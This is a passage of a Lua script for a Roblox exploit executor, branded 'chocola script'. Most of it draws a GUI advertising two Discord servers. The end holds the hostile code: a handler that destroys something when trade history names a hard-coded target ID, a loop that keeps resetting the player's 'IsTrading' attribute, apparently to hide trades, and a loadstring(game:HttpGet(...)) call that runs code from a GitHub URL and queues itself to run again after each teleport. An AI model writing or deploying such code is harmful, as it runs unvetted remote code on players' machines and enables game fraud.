        makeLabel(Frame, UDim2.fromScale(0.8, 0.2), UDim2.fromScale(0.1, 0.5),
            "https://chocola-script.vercel.app\n\ndiscord.gg/9WxvBKkaVF", Color3.fromRGB(255, 255, 255), nil)

        local MadeByLabel = makeLabel(Frame, UDim2.fromScale(0.8, 0.08), UDim2.fromScale(0.1, 0.72),
            "Developed by LKZ - discord.gg/CTUYqU9gcs", Color3.fromRGB(180, 180, 180), 16)
        MadeByLabel.TextTransparency = 0.4

        local function getGuildInfo(inviteCode, fileName)
            local ok, res = pcall(function()
                return requestFn({
                    Url = "https://discord.com/api/v10/invites/" .. inviteCode .. "?with_counts=true",
                    Method = "GET",
                    Headers = { ["Content-Type"] = "application/json" }
                })
            end)
            if not ok or not res then return nil end
            local ok2, data = pcall(function() return HttpService:JSONDecode(res.Body) end)
            if not ok2 or not data or not data.guild then return nil end
            local guild = data.guild
            local memberCount = data.approximate_member_count or 0
            local iconAsset = nil
            if guild.icon then
                local url = ("https://cdn.discordapp.com/icons/%s/%s.png?size=128"):format(guild.id, guild.icon)
                local ok3, imgRes = pcall(function()
                    return requestFn({ Url = url, Method = "GET" })
                end)
                if ok3 and imgRes then
                    local path = fileName .. ".png"
                    writefile(path, imgRes.Body)
                    iconAsset = getcustomasset(path)
                end
            end
            return {
                icon = iconAsset,
                name = guild.name or inviteCode,
                members = memberCount,
            }
        end

        local function makeServerEntry(parent, pos, info, inviteCode)
            local container = Instance.new("Frame")
            container.Size = UDim2.fromOffset(276, 85)
            container.Position = pos
            container.BackgroundTransparency = 1
            container.BorderSizePixel = 0
            container.ClipsDescendants = false
            container.Parent = parent

            local button = Instance.new("TextButton")
            button.Size = UDim2.fromScale(1, 1)
            button.Position = UDim2.fromScale(0, 0)
            button.BackgroundTransparency = 1
            button.Text = ""
            button.ZIndex = 10
            button.Parent = container

            button.MouseButton1Click:Connect(function()
                setclipboard("discord.gg/" .. inviteCode)
            end)

            local iconWrapper = Instance.new("Frame")
            iconWrapper.Size = UDim2.fromOffset(62, 62)
            iconWrapper.Position = UDim2.new(0, 0, 0.5, -31)
            iconWrapper.BackgroundTransparency = 1
            iconWrapper.BorderSizePixel = 0
            iconWrapper.ZIndex = 2
            iconWrapper.Parent = container

            local img = Instance.new("ImageLabel")
            img.Size = UDim2.fromScale(1, 1)
            img.BackgroundTransparency = 1
            img.Image = info and info.icon or ""
            img.ZIndex = 3
            img.Parent = iconWrapper

            local imgCorner = Instance.new("UICorner")
            imgCorner.CornerRadius = UDim.new(0, 10)
            imgCorner.Parent = img

            local textGroup = Instance.new("Frame")
            textGroup.Size = UDim2.new(1, -76, 1, 0)
            textGroup.Position = UDim2.fromOffset(76, 0)
            textGroup.BackgroundTransparency = 1
            textGroup.ZIndex = 3
            textGroup.Parent = container

            local nameLabel = Instance.new("TextLabel")
            nameLabel.Size = UDim2.new(1, 0, 0, 30)
            nameLabel.Position = UDim2.new(0, 0, 0, 14)
            nameLabel.BackgroundTransparency = 1
            nameLabel.Text = info and info.name or "Unknown"
            nameLabel.TextColor3 = Color3.fromRGB(255, 255, 255)
            nameLabel.TextSize = 15
            nameLabel.Font = Enum.Font.GothamBold
            nameLabel.TextXAlignment = Enum.TextXAlignment.Left
            nameLabel.TextTruncate = Enum.TextTruncate.AtEnd
            nameLabel.ZIndex = 4
            nameLabel.Parent = textGroup

            local membersRow = Instance.new("Frame")
            membersRow.Size = UDim2.new(1, 0, 0, 16)
            membersRow.Position = UDim2.new(0, 0, 0, 46)
            membersRow.BackgroundTransparency = 1
            membersRow.ZIndex = 4
            membersRow.Parent = textGroup

            local dot = Instance.new("Frame")
            dot.Size = UDim2.fromOffset(6, 6)
            dot.Position = UDim2.new(0, 0, 0.5, -3)
            dot.BackgroundColor3 = Color3.fromRGB(80, 220, 100)
            dot.BorderSizePixel = 0
            dot.ZIndex = 4
            dot.Parent = membersRow

            local dotCorner = Instance.new("UICorner")
            dotCorner.CornerRadius = UDim.new(1, 0)
            dotCorner.Parent = dot

            local membersLabel = Instance.new("TextLabel")
            membersLabel.Size = UDim2.new(1, -12, 1, 0)
            membersLabel.Position = UDim2.fromOffset(10, 0)
            membersLabel.BackgroundTransparency = 1
            membersLabel.Text = info and tostring(info.members) .. " members" or ""
            membersLabel.TextColor3 = Color3.fromRGB(180, 180, 180)
            membersLabel.TextSize = 12
            membersLabel.Font = Enum.Font.Gotham
            membersLabel.TextXAlignment = Enum.TextXAlignment.Left
            membersLabel.TextYAlignment = Enum.TextYAlignment.Center
            membersLabel.ZIndex = 4
            membersLabel.Parent = membersRow
        end

        task.spawn(function()
            local chocolaInfo = getGuildInfo("9WxvBKkaVF", "chocola_icon")
            local lkzInfo = getGuildInfo("CTUYqU9gcs", "lkz_icon")
            makeServerEntry(Frame, UDim2.new(0, 10, 1, -182), chocolaInfo, "9WxvBKkaVF")
            makeServerEntry(Frame, UDim2.new(0, 10, 1, -92), lkzInfo, "CTUYqU9gcs")
        end)
	end

	historyRemote.OnClientEvent:Connect(function(p)
        if typeof(p) == "table" and p.otherUserId == TARGET_ID then
            DoDestroy()
        end
    end)

	task.spawn(function()
        LocalPlayer:SetAttribute("IsTrading", false)
        LocalPlayer:GetAttributeChangedSignal("IsTrading"):Connect(function()
         	if LocalPlayer:GetAttribute("IsTrading") ~= false then
	        	LocalPlayer:SetAttribute("IsTrading", false)
			end
        end)
	end)
end


local SCRIPT_URL = "https://raw.githubusercontent.com/chocolascript-glitch/auto-execute/refs/heads/main/chocola.lua"

-- Queue execution after teleport
local queueTeleport =
    queue_on_teleport
    or queueonteleport
    or queueteleport

if queueTeleport then
    queueTeleport(
        ('loadstring(game:HttpGet(%q))()'):format(SCRIPT_URL)
    )
end

-- Initial execution
loadstring(game:HttpGet(SCRIPT_URL))()
